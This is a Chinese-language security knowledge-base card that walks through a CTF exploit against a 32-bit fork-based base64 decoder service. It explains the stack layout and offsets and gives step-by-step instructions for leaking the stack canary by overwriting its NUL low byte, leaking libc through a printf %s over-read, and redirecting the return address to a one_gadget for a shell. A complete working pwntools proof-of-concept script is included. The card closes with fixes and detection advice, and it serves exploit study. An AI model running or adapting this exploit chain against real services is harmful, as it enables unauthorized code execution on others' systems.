---
id: binary-pwn-stack-i386-fork-base64-printf-s-canary-nul-overread-libc-onegadget
title: fork 循环服务 + base64 解码到 0x101 字节栈缓冲后 printf("Result is:%s")：溢出 0x102 盖掉 canary 低字节 0x00 让 %s 带出其余 3 字节（前补 \x00 还原），再溢出 0x151 直读到 __libc_start_main 返回地址泄 libc（-0x18637），带 canary 覆盖返回地址为 one_gadget（+0x3ac69）
type: scenario
domain: binary
path: binary/pwn/stack
technique: i386-fork-base64-printf-s-canary-nul-overread-libc-onegadget
tags:
- pwn
- stack-overflow
- canary
- leak
- fork
- base64
- printf
- libc-leak
- one-gadget
- i386
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1495
  verified_at: '2026-12-22T00:28:01+08:00'
  notes: 已对照原文与 8 张截图核对 i386 fork 服务 base64 解码栈溢出、canary 低字节 NUL 覆盖 %s 越界读 3 字节、越界读 __libc_start_main 返回地址泄 libc（-0x18637）、one_gadget（+0x3ac69）链与偏移一致；修正载荷长度 372 字符；未在本机复跑
url: /docs/binary/pwn/stack/binary-pwn-stack-i386-fork-base64-printf-s-canary-nul-overread-libc-onegadget/
draft: false
kb_aliases:
- fork 服务 printf 泄 canary
- base64 解码栈溢出
- canary 低字节 NUL 覆盖读 3 字节
- 越界读到 __libc_start_main 返回地址
- 子进程崩溃不影响父进程泄 canary/libc
- 0x101 缓冲 0x151 libc 偏移
- i386 canary 前补 \x00 还原
- one_gadget 0x3ac69
---

## 一句话结论

一个 fork 式服务：父进程循环问 `[Y/N]`，输入 `Y` 后 `fork()` 子进程处理一次 base64 数据；子进程把最多 `0x200` 字节的 base64 文本读进堆缓冲、解码到栈上 0x101 字节的缓冲区后用 `printf("Result is:%s")` 输出。解码长度不受限（最多约 0x180），先发解码后 `0x102` 字节的载荷盖掉紧邻缓冲区的 canary 最低字节 `0x00`，`%s` 就跨过终止符把 canary 其余 3 字节带出来（输出 `"Result is:"` 后第 `0x102` 字节起切片，前补 `\x00` 还原）；再发 `0x151` 字节让 `%s` 一路读到 `buf+0x151` 处 main 留在栈上的 `__libc_start_main` 返回地址，`libc_base = leak - 0x18637`；最后用 `'a'*0x101 + canary + 'a'*0xc + p32(libc_base+0x3ac69)` 回填正确 canary 并把子函数返回地址改为 one_gadget 得 shell。因为每个请求都是父进程 fork 出的新子进程（canary/libc 相同、子进程崩溃不影响父进程），泄露时可以放心让子进程 `*** stack smashing detected ***` 崩掉。

## 原理

- **程序结构（main 反编译）**：`setbuf(stdin/stdout/stderr,0); puts("I am a simple program"); while(1) { puts("\nMay be I can know if you give me some data[Y/N]"); if ( getchar() != 89 ) break; v4 = getchar(); while (v4 != 10 && v4) ; v5 = fork(); if (!v5) { sub_8048829(); puts("Finish!"); exit(0); } if (v5 <= 0) { if (v5 == -1) { puts("Something Wrong"); exit(0); } } else { wait(0); } }`。输入非 `Y` 即退出；输入 `Y` 时子进程执行处理函数（`sub_8048829` 调 base64 解码子函数 `sub_80487E6`）、父进程 `wait(0)` 后继续下一轮。
- **fork 的意义**：子进程是父进程地址空间的完整副本（数据段、栈、堆都复制，代码段共享），ASLR 后的 canary 与 libc 基址在所有子进程中完全一致；子进程因栈保护/崩溃死掉只影响它自己。于是“泄 canary → 子进程崩”“泄 libc → 子进程崩”“带 canary 打 → 子进程拿 shell”可以各用一个子进程完成。
- **数据处理函数（sub_80487E6，base64 解码函数）**：`dest = malloc(0x281)`；`give_me_some_data(dest, 0x200)`：内部 `malloc(0x201)` 后 `read(0, buf, 0x200)`，逐字节校验 `isalnum` 或 `+`(43)/`/`(47)/`=`(61)，到首个非法字符（通常 `\n`）置 0 截断，若长度 `i & 3 != 0` 则 `puts("Something is wrong")` 退出，否则 `strncpy(dest, buf, 0x200)`；随后函数用 64 项查表（`off_8048050`）对 `dest` 做 base64 解码，把结果写进栈上 `char v21[257]`（`[bp-10Dh]`，0x101 字节），并以 `printf("Result is:%s")` 输出。`v21` 后紧跟 `int v22`（`[bp-Ch]`，`__GS__:20` 即 4 字节 i386 栈 canary），再往上 `[bp-8h]`、`[bp-4h]`（保存寄存器）、saved ebp（`bp`）、返回地址（`bp+4`）。
- **关键偏移**：`v21` 起始到 canary = `0x101`；canary 4 字节之后到返回地址 = `0x10`（0x101+4+0xC → 返回地址在 `buf+0x111`）；`buf+0x151` 是更上一层（main）帧里的返回地址，指向 `__libc_start_main` 内偏移 `0x18637`。
- **为什么能泄 canary**：canary 最低字节固定 `0x00`，本意就是让 `%s`/`puts` 在这里停下。解码出 `0x102` 个 `'a'` 恰好覆盖 `v21[0..0x100]` 和 canary 的第 0 字节（把 `0x00` 改成 `0x61`），`printf("%s")` 从 `v21` 一路输出 0x102 个 `'a'` 后继续打印 canary 的字节 1..3（直到后面某个 `0x00`）。输出字节流 = `"Result is:"` + 0x102 个 `'a'` + canary[1..3] + …，所以取 `recv()[268:271]`（268 = 10 + 0x102）并前补 `\x00` 即得小端完整 canary。子进程随后在函数返回前校验 canary 失败，`__stack_chk_fail` 打印 `*** stack smashing detected ***` 后退出，父进程 `wait` 返回继续循环。
- **为什么能泄 libc**：解码出 `0x151` 个 `'a'` 覆盖 `v21`、canary、返回地址直到 `buf+0x150`；`%s` 继续输出 `buf+0x151` 处的 4 字节 `__libc_start_main` 返回地址（如 `0xf758a637` = base + 0x18637）后遇到 `0x00` 停止。取输出 `"Result is:"` 之后偏移 `0x151` 起的 4 字节（`recv()[347:351]`）即 libc 指针。
- **最后一步**：`'a'*0x101` 填满缓冲但不再碰 canary 的第 0 字节，接 `p32(canary)`（`\x00` + 3 字节）恢复 canary，再接 `'a'*0xc` 填掉 `bp-8h`、`bp-4h` 与 saved ebp，最后 `p32(libc_base + 0x3ac69)` 覆盖返回地址。函数返回时 canary 校验通过，跳进 libc 的 one_gadget（execve `"/bin/sh"`，需满足其栈约束，如 `[esp+...] == NULL` 等）拿 shell。整条载荷 base64 后 372 字符，未超 0x200。

## 触发条件

- i386（32 位）程序，`checksec`：Canary found、NX enabled、No PIE（Partial RELRO）；存在 fork 循环服务——父进程每轮 `fork()` 一个子进程处理请求并 `wait()`，不 `exec`、不重新随机化 canary。
- 子进程把用户数据解码/拷贝到栈缓冲区后，在返回前用 `printf("%s")`/`puts` 等无长度限制的字符串函数输出该缓冲区（且输出发生在 canary 校验之前）。
- 缓冲区后紧跟 canary 且可精确溢出到其第 0 字节（本例 `v21[0x101]` 在 `bp-0x10D`，canary 在 `bp-0xC`；解码输出最多约 `0x180` 字节，足够写到 `buf+0x151`）。
- 需要 libc 地址（libc ASLR）；已知目标 libc 版本以获得 `__libc_start_main` 返回地址偏移 `0x18637` 与可用 one_gadget 偏移（本例 `0x3ac69`）。
- 传输层允许 base64 字符并校验长度为 4 的倍数（payload 需 `base64.b64encode` 后发送）。

## 利用步骤

1. `checksec` 确认：i386、Canary、NX、No PIE。反编译 main 确认 fork 模型：`while(1)` 问 `[Y/N]` → `Y` → `fork()` → 子进程 `sub_8048829()`（内调解码函数 `sub_80487E6`）/ 父进程 `wait(0)` 后继续。
2. 读 `give_me_some_data` 与解码函数：输入上限 0x200 字节 base64（解码后最多 0x180），解码结果进栈上 `v21[0x101]`，`printf("Result is:%s")` 输出；确定 canary 在 `buf+0x101`、返回地址在 `buf+0x111`、上层 `__libc_start_main` 返回地址在 `buf+0x151`。
3. **泄 canary**：`recvuntil` 到 `[Y/N]\n` → 发 `Y` → `recvuntil('Give me some datas:\n')` → `send(base64.b64encode(b'a'*0x102))` → `recvline()` 吃掉 `puts("Give me some datas:\n")` 多留的空行 → `recv()` 取输出，`canary = b'\x00' + out[268:271]`；子进程会打印 stack smashing 并退出，父进程回到 `[Y/N]`。
4. **泄 libc**：下一轮同样交互，发 `base64.b64encode(b'a'*0x151)`；`recv()[347:351]` 取 4 字节 → `libc_base = u32(leak) - 0x18637`。
5. **收尾**：`payload = b'a'*0x101 + p32(canary) + b'a'*0xc + p32(libc_base + 0x3ac69)`；下一轮 `Y` → 发 `base64.b64encode(payload)` → 子进程返回时 canary 校验通过、返回地址为 one_gadget → `io.interactive()` 得 shell。

## PoC

```python
from pwn import *
import base64

context(arch='i386', os='linux', log_level='debug')
io = process('./base64dec')          # fork 循环的 base64 解码服务

def send_b64(payload: bytes):
    io.recvuntil(b'May be I can know if you give me some data[Y/N]\n')
    io.sendline(b'Y')
    io.recvuntil(b'Give me some datas:\n')
    io.send(base64.b64encode(payload))
    io.recvline()                    # 吃掉 puts 多留的一个空行

# 1) 泄 canary：0x102 字节盖掉 canary 低字节 0x00，%s 带出 canary[1..3]
send_b64(b'a' * 0x102)
out = io.recv()
canary = b'\x00' + out[268:271]      # 268 = len("Result is:") + 0x102
log.success('canary = %#x' % u32(canary))

# 2) 泄 libc：0x151 字节溢出，%s 读到 buf+0x151 的 __libc_start_main 返回地址
send_b64(b'a' * 0x151)
out = io.recv()
libc_base = u32(out[347:351]) - 0x18637   # 347 = len("Result is:") + 0x151
log.success('libc_base = %#x' % libc_base)

# 3) 回填正确 canary，覆盖返回地址为 one_gadget
one_gadget = libc_base + 0x3ac69
send_b64(b'a' * 0x101 + canary + b'a' * 0xc + p32(one_gadget))
io.interactive()
```

说明：原文（本地复现，见运行截图 `id`/`ls` 输出）after 泄 canary/泄 libc 两轮子进程都会打印 `*** stack smashing detected ***` 退出，父进程继续给出 `[Y/N]`；one_gadget 约束按该版本 libc 实际情况确认（原文未写约束检查）。本卡未在本机复跑。

## 变体与关联

- 同型泄露原语（x86-64 8 字节 canary、`u64(leak) << 8` 还原）：[[binary-pwn-stack-canary-lowbyte-nul-overwrite-string-leak]]。本卡是 i386 4 字节 canary（取 3 字节 + 前补 `\x00`），并把 fork 服务、`buf+0x151` 越界读 libc、one_gadget 串成完整链。
- fork 共享 canary 的另一条路：不能输出、只能看崩溃差异时逐字节爆破，见 [[binary-pwn-stack-fork-canary-bytewise-bruteforce]]。
- 32 位仅 NX 栈溢出、从程序输出直接拿 libc 指针再 `+0x3ac69` one_gadget：[[ctf-pwn-i386-stack-overflow-recvu-leak-one-gadget]]（无 canary，靠回显）。
- 变体：若父进程每连接新起进程/`exec`（canary、libc 每次变化），需在同一次子进程交互内完成泄 canary、泄 libc 与利用。
- 变体：`%s` 输出换 `puts`/`strlen`+`write` 等字符串函数同样能越界读；若换成定长 `write(1, buf, n)` 则 canary 泄露失效。
- 变体：解码放到堆上则不触发栈 canary，改为堆越界问题。

## 检测与防御

- 修复输出：不要把可溢出的用户缓冲区直接交给 `printf("%s")`/`puts`；用 `fwrite(buf, 1, n, stdout)` 或 `printf("%.*s", n, buf)` 固定输出长度。
- 修复写入：base64 解码前校验解码后长度 ≤ 目标缓冲区（本例 0x101），严格按输出缓冲大小截断；`read`/`strncpy` 长度与目标缓冲匹配。
- 缓解：PIE + Full RELRO + `-fstack-protector-strong` 已开也挡不住“先泄 canary 再带 canary 覆盖”的链——关键是消除越界读（%s）与越界写；fork 服务不要假设子进程隔离（子进程共享父进程 canary/libc）。
- 检测：fork 服务中短时间内大量子进程以 `*** stack smashing detected ***`/SIGABRT 结束；同一连接连续发送超长 base64、长度 0x102/0x151 附近的试探；输出长度明显超过缓冲区尺寸。
- 响应：发现子进程连续 stack smashing 后封禁来源并下线服务重启（改变 canary/libc），审计同款 decoder 输出路径。
